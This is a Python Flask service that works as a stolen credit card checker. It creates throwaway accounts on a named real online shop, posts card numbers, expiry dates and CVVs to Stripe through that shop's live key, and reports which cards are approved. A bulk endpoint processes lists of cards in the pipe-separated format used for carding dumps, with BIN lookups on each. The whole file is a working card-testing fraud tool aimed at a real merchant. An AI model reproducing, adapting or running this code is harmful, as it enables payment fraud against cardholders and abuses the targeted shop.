from flask import Flask, request, jsonify
import aiohttp
import re
import random
import string
import logging
import asyncio

app = Flask(__name__)

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

async def full_stripe_check(cc, mm, yy, cvv):
    async with aiohttp.ClientSession() as session:
        session.headers.update({
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36'
        })

        if len(yy) == 4:
            yy = yy[-2:]

        try:
            async with session.get('https://shop.wiseacrebrew.com/account/') as login_page_res:
                login_page_text = await login_page_res.text()
                login_nonce_match = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', login_page_text)
                if not login_nonce_match:
                    return {"status": "Declined", "response": "Failed to get login nonce.", "decline_type": "process_error"}
                login_nonce = login_nonce_match.group(1)

            random_email = ''.join(random.choices(string.ascii_lowercase + string.digits, k=12)) + '@gmail.com'
            register_data = {
                'email': random_email, 'password': 'Password123!', 'woocommerce-register-nonce': login_nonce,
                '_wp_http_referer': '/account/', 'register': 'Register',
            }
            await session.post('https://shop.wiseacrebrew.com/account/', data=register_data)

            async with session.get('https://shop.wiseacrebrew.com/account/add-payment-method/') as payment_page_res:
                payment_page_text = await payment_page_res.text()
                payment_nonce_match = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', payment_page_text)
                if not payment_nonce_match:
                    return {"status": "Declined", "response": "Failed to get payment nonce.", "decline_type": "process_error"}
                ajax_nonce = payment_nonce_match.group(1)

            stripe_data = (
                f'type=card&card[number]={cc}&card[cvc]={cvv}&card[exp_year]={yy}&card[exp_month]={mm}'
                '&key=pk_live_51Aa37vFDZqj3DJe6y08igZZ0Yu7eC5FPgGbh99Zhr7EpUkzc3QIlKMxH8ALkNdGCifqNy6MJQKdOcJz3x42XyMYK00mDeQgBuy'
            )
            async with session.post('https://api.stripe.com/v1/payment_methods', data=stripe_data) as stripe_response:
                if stripe_response.status == 402:
                    error_message = (await stripe_response.json()).get('error', {}).get('message', 'Declined by Stripe.')
                    return {"status": "Declined", "response": error_message, "decline_type": "card_decline"}
                payment_token = (await stripe_response.json()).get('id')
                if not payment_token:
                    return {"status": "Declined", "response": "Failed to retrieve Stripe token.", "decline_type": "process_error"}

            site_data = {
                'action': 'create_and_confirm_setup_intent', 'wc-stripe-payment-method': payment_token,
                'wc-stripe-payment-type': 'card', '_ajax_nonce': ajax_nonce,
            }
            async with session.post('https://shop.wiseacrebrew.com/?wc-ajax=wc_stripe_create_and_confirm_setup_intent', data=site_data) as final_response:
                response_json = await final_response.json()

                if "Unable to verify your request" in response_json.get('messages', ''):
                    return {"status": "Declined", "response": "Unable to verify request.", "decline_type": "process_error"}
                if response_json.get('success') is False or response_json.get('status') == 'error':
                    error_message = (response_json.get('data', {}).get('error', {}).get('message') or
                                    re.sub('<[^<]+?>', '', response_json.get('messages', 'Declined by website.')))
                    return {"status": "Declined", "response": error_message.strip(), "decline_type": "card_decline"}
                if response_json.get('status') == 'succeeded':
                    return {"status": "Approved", "response": "Payment method successfully added.", "decline_type": "none"}
                else:
                    return {"status": "Declined", "response": "Unknown response from website.", "decline_type": "process_error"}

        except Exception as e:
            logger.error(f"Error in full_stripe_check for card {cc[:6]}: {str(e)}")
            return {"status": "Declined", "response": f"An unexpected error occurred: {str(e)}", "decline_type": "process_error"}

async def get_bin_info(bin_number):
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_number}') as response:
                return await response.json() if response.status == 200 else {}
    except Exception as e:
        logger.error(f"Error fetching bin info for {bin_number}: {str(e)}")
        return {}

@app.route('/check', methods=['GET'])
async def check_card_endpoint():
    card_str = request.args.get('card')
    
    if not card_str:
        return jsonify({"error": "Please provide card details using the 'card' parameter in the URL."}), 400

    match = re.match(r'(\d{16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})', card_str)
    if not match:
        return jsonify({"error": "Invalid card format. Use CC|MM|YY|CVV."}), 400

    cc, mm, yy, cvv = match.groups()
    check_result = await full_stripe_check(cc, mm, yy, cvv)
    bin_info = await get_bin_info(cc[:6])

    final_result = {
        "status": check_result["status"],
        "response": check_result["response"],
        "decline_type": check_result["decline_type"],
        "bin_info": {
            "brand": bin_info.get('brand', 'Unknown'), "type": bin_info.get('type', 'Unknown'),
            "country": bin_info.get('country_name', 'Unknown'), "country_flag": bin_info.get('country_flag', ''),
            "bank": bin_info.get('bank', 'Unknown'),
        }
    }
    logger.info(f"Processed single card check: {card_str[:6]} - {check_result['status']}")
    return jsonify(final_result)

@app.route('/mass_check', methods=['POST'])
async def mass_check_endpoint():
    data = request.get_json()
    if not data or 'cards' not in data or not isinstance(data['cards'], list):
        return jsonify({"error": "Please provide a list of cards in JSON format."}), 400

    results = []
    for card_str in data['cards']:
        match = re.match(r'(\d{16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})', card_str)
        if not match:
            results.append({"card": card_str, "status": "Declined", "response": "Invalid card format.", "decline_type": "process_error", "bin_info": {}})
            continue

        cc, mm, yy, cvv = match.groups()
        check_result = await full_stripe_check(cc, mm, yy, cvv)
        bin_info = await get_bin_info(cc[:6])

        final_result = {
            "card": card_str,
            "status": check_result["status"],
            "response": check_result["response"],
            "decline_type": check_result["decline_type"],
            "bin_info": {
                "brand": bin_info.get('brand', 'Unknown'), "type": bin_info.get('type', 'Unknown'),
                "country": bin_info.get('country_name', 'Unknown'), "country_flag": bin_info.get('country_flag', ''),
                "bank": bin_info.get('bank', 'Unknown'),
            }
        }
        results.append(final_result)
        await asyncio.sleep(1)  # Rate limit

    logger.info(f"Processed mass check for {len(data['cards'])} cards")
    return jsonify(results)

@app.route('/bin_info', methods=['GET'])
async def bin_info_endpoint():
    bin_number = request.args.get('bin')
    if not bin_number or not re.match(r'^\d{6}$', bin_number):
        return jsonify({"error": "Please provide a valid 6-digit BIN."}), 400

    bin_info = await get_bin_info(bin_number)
    return jsonify({
        "brand": bin_info.get('brand', 'Unknown'),
        "type": bin_info.get('type', 'Unknown'),
        "country": bin_info.get('country_name', 'Unknown'),
        "country_flag": bin_info.get('country_flag', ''),
        "bank": bin_info.get('bank', 'Unknown')
    })

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=10000)
